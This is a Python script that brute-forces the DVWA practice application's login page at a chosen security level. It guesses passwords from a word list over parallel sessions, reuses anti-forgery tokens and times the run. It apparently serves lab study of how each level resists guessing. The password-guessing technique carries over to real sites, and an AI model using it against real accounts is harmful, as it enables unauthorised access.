# Guesses a DVWA password from words.txt, at one level.
# python3 brute.py low|medium|high|impossible [user] [how many guesses at once]
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from dvwa import Session

LEVEL = sys.argv[1] if len(sys.argv) > 1 else "low"
USER = sys.argv[2] if len(sys.argv) > 2 else "pablo"
AT_ONCE = int(sys.argv[3]) if len(sys.argv) > 3 else 1
words = open("words.txt").read().split()
found, tries = [], 0


def guess(me, user, word):
    ask = me.post if LEVEL == "impossible" else me.get        # me.token comes from the answer before this one
    page = ask("/vulnerabilities/brute/", username=user, password=word, Login="Login", user_token=me.token)[1]
    return "Welcome to the password protected area" in page


def work(number):
    global tries
    for word in words[number::AT_ONCE]:
        if found:
            return
        tries += 1
        if guess(visitors[number], USER, word):
            found.append(word)


with ThreadPoolExecutor(AT_ONCE) as pool:
    visitors = list(pool.map(lambda _: Session(LEVEL), range(AT_ONCE)))      # PHP answers one request per session at a time
    for _ in range(2 if AT_ONCE > 10 else 0):                                # makes the server start enough workers first
        list(pool.map(lambda me: guess(me, "nobody", "x"), visitors))
    started = time.time()
    list(pool.map(work, range(AT_ONCE)))
answer = f"{found[0][:3]}…" if found else "nothing"
print(f"{LEVEL:11}{AT_ONCE:3} at once: {answer} after {tries} tries and {time.time() - started:.0f} seconds")
